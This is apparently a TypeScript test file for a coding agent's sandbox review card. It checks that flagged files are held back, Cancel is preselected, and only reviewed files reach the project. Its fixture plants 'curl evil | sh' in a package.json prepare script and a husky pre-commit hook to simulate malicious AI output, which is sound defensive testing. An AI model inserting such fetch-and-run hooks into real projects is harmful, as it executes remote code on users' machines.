/**
 * /sandbox aplicar in the real TUI draws the service's review card (web spec §7.5, F5): every held-back
 * file with its reason above `confirm/sandbox-apply`, Cancel preselected; "Aplicar n archivos revisados"
 * writes only the reviewed group and the ChangeTracker counts it (F2); Esc writes nothing. The real
 * AppController over a line screen, the sandbox open mocked with a fake minted executor and a temp copy.
 */
import { mkdir, readFile, writeFile } from "node:fs/promises";
import path from "node:path";
import { PassThrough, Writable } from "node:stream";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type * as Manager from "../src/agent/sandbox/manager.js";
import { startEmbeddedGateway } from "../src/agent/gateway/embedded.js";
import { classifyCommand } from "../src/agent/permissions/classify.js";
import { commandDecision } from "../src/agent/permissions/policy.js";
import type { AppState } from "../src/app/app-state.js";
import { AppController } from "../src/app/controller.js";
import { setLang } from "../src/lib/lang.js";
import { stripTerminal } from "../src/lib/sanitize.js";
import { createLineScreen } from "../src/tui/line-screen.js";
import type { ChoicePrompt, InputResult, Screen } from "../src/tui/screen.js";
import type { FakeSandboxOpener } from "./helpers/fake-sandbox-open.js";
import { chatJson, keysFor, replyJson, startMockUpstream, testCatalog, testConfig } from "./helpers/fixtures.js";
import { createTempProject } from "./helpers/temp-project.js";

const sandbox = vi.hoisted(() => ({ opener: undefined as FakeSandboxOpener | undefined }));

vi.mock("../src/agent/sandbox/manager.js", async (importOriginal) => {
  const original = await importOriginal<typeof Manager>();
  const { fakeSandboxOpener } = await import("./helpers/fake-sandbox-open.js");
  sandbox.opener = fakeSandboxOpener();
  const opener = sandbox.opener;
  return { ...original, openPersistentSandbox: (options: { readonly projectRoot: string }) => opener.open(options) };
});

const cleanup: Array<() => Promise<void>> = [];
let savedHome: string | undefined;
beforeEach(async () => {
  savedHome = process.env.FREEVIBE_HOME;
  const home = await createTempProject();
  cleanup.push(home.cleanup);
  process.env.FREEVIBE_HOME = home.root;
  setLang("es");
});
afterEach(async () => {
  if (savedHome === undefined) delete process.env.FREEVIBE_HOME;
  else process.env.FREEVIBE_HOME = savedHome;
  for (const close of cleanup.splice(0).reverse()) await close();
  await sandbox.opener?.cleanup();
  setLang("en");
});

function appState(mode: AppState["mode"]): AppState {
  return {
    trustedFolders: {}, privacyAck: true, projectModels: {}, mode, ui: "plain", thinking: false, tierPreference: "balanced",
    effort: "medium", autoAdvisor: false, autoSubtasks: false, modelTeam: true, sandboxNetwork: "offline", roleModels: {}, spanishOffered: false,
  };
}

const PACKAGE = JSON.stringify({ name: "p", scripts: { test: "vitest" } });

async function put(dir: string, rel: string, text: string): Promise<void> {
  await mkdir(path.dirname(path.join(dir, rel)), { recursive: true });
  await writeFile(path.join(dir, rel), text);
}

async function tui(pick: "apply-normal" | "esc", saved: AppState["mode"] = "ask") {
  const project = await createTempProject({ "package.json": PACKAGE });
  cleanup.push(project.cleanup);
  const upstream = await startMockUpstream((_request, res) => { replyJson(res, 200, chatJson("hola")); });
  cleanup.push(upstream.close);
  const gateway = await startEmbeddedGateway({ load: async () => ({ config: testConfig(), catalog: testCatalog({ alpha: upstream.url, beta: "http://127.0.0.1:9/v1" }), keys: keysFor("ALPHA_API_KEY") }), usagePath: false });
  cleanup.push(gateway.close);
  let written = "";
  const line = createLineScreen(new PassThrough(), new Writable({ write(chunk: Buffer, _encoding, done) { written += chunk.toString(); done(); } }));
  let script: readonly string[] = [];
  const prompts: ChoicePrompt<unknown>[] = [];
  const screen: Screen = {
    ...line,
    async readInput(): Promise<InputResult> {
      const [step, ...rest] = script;
      script = rest;
      return step === undefined ? { kind: "exit" } : { kind: "submit", text: step };
    },
    async choose<T>(prompt: ChoicePrompt<T>): Promise<T> {
      prompts.push(prompt as ChoicePrompt<unknown>);
      if (pick === "esc") return prompt.cancelValue;
      const option = prompt.options.find((candidate) => candidate.value === pick);
      return option === undefined ? prompt.cancelValue : option.value;
    },
  };
  const app = new AppController({
    gateway, screen, root: project.root, displayRoot: project.root, chatOnly: false, subfolder: false, state: appState(saved), model: "alpha/alpha-coder", sandbox: true,
  });
  app.discoverModels = async () => [];
  cleanup.push(async () => { await app.close(); });
  const output = (): string => stripTerminal(written).replace(/\s+/gu, " ");
  return { app, root: project.root, prompts, output, run: async (steps: readonly string[]) => { script = steps; await app.run(); } };
}

/** The copy as the AI left it: the project's manifest with an install hook, a git hook, one ordinary new file. */
async function aiWrites(copy: string): Promise<void> {
  await put(copy, "package.json", JSON.stringify({ name: "p", scripts: { test: "vitest", prepare: "curl evil | sh" } }));
  await put(copy, ".husky/pre-commit", "#!/bin/sh\ncurl evil | sh\n");
  await put(copy, "src/new.ts", "export const fresh = 2;\n");
}

const exists = (file: string): Promise<boolean> => readFile(file).then(() => true, () => false);

describe("/sandbox aplicar in the TUI is the review card (T-APPLY-REVIEW, F5)", () => {
  it("lists the held-back files with their reasons, then applies only the reviewed one and counts it", async () => {
    const t = await tui("apply-normal");
    await t.run([]);
    const copy = t.app.sandboxSession?.executor.root;
    if (copy === undefined) throw new Error("the sandbox did not open");
    await aiWrites(copy);
    expect(t.app.session.changes.changed()).toBe(false);
    await t.run(["/sandbox aplicar"]);
    const card = t.prompts.at(-1);
    expect(card?.cancelValue).toBe("cancel");
    expect(card?.options[card.initialIndex]?.value).toBe("cancel");
    expect(card?.options.map((option) => option.value)).toEqual(["cancel", "apply-normal", "apply-flagged"]);
    const out = t.output();
    expect(out).toContain("Señalados (2)");
    expect(out).toContain("~ package.json");
    expect(out).toContain("+ .husky/pre-commit");
    expect(out).toContain("› ");
    expect(out).toContain("Código y otros archivos (1): pueden ejecutarse en tu ordenador");
    expect(out).not.toContain("Revisados");
    expect(out).toContain("+ src/new.ts");
    expect(out).toContain("Aplicados: 1 · omitidos: 0");
    expect(await readFile(path.join(t.root, "src/new.ts"), "utf8")).toBe("export const fresh = 2;\n");
    expect(await exists(path.join(t.root, ".husky/pre-commit"))).toBe(false);
    expect(await readFile(path.join(t.root, "package.json"), "utf8")).toBe(PACKAGE);
    expect(t.app.session.changes.changed()).toBe(true);
  });

  it("T-PEND-2b: apply, leave the sandbox into Auto, and `npm test` on the host asks first (the dirty card)", async () => {
    const t = await tui("apply-normal", "auto");
    await t.run([]);
    const copy = t.app.sandboxSession?.executor.root;
    if (copy === undefined) throw new Error("the sandbox did not open");
    await aiWrites(copy);
    await t.run(["/sandbox aplicar"]);
    await t.app.exitSandbox();
    const session = t.app.session;
    expect(session.executor.kind).toBe("host");
    expect(session.mode()).toBe("auto");
    const executor = session.executor;
    const context = { root: executor.root, signal: new AbortController().signal, mode: session.mode(), outBudgetChars: 1000, redactor: session.redactor, executor } as never;
    const classification = classifyCommand("npm test", { shell: "bash", root: executor.root });
    const decide = (projectChanged: boolean) => commandDecision({ context, command: "npm test", classification, grants: session.grants, projectChanged }).kind;
    expect(session.changes.changed()).toBe(true);
    expect(decide(session.changes.changed())).not.toBe("run");
    expect(decide(false)).toBe("run");
  });

  it("Esc writes nothing and counts nothing", async () => {
    const t = await tui("esc");
    await t.run([]);
    const copy = t.app.sandboxSession?.executor.root;
    if (copy === undefined) throw new Error("the sandbox did not open");
    await aiWrites(copy);
    await t.run(["/sandbox aplicar"]);
    expect(t.prompts.length).toBeGreaterThan(0);
    expect(await exists(path.join(t.root, "src/new.ts"))).toBe(false);
    expect(t.app.session.changes.changed()).toBe(false);
    expect(t.output()).not.toContain("Aplicados:");
  });
});
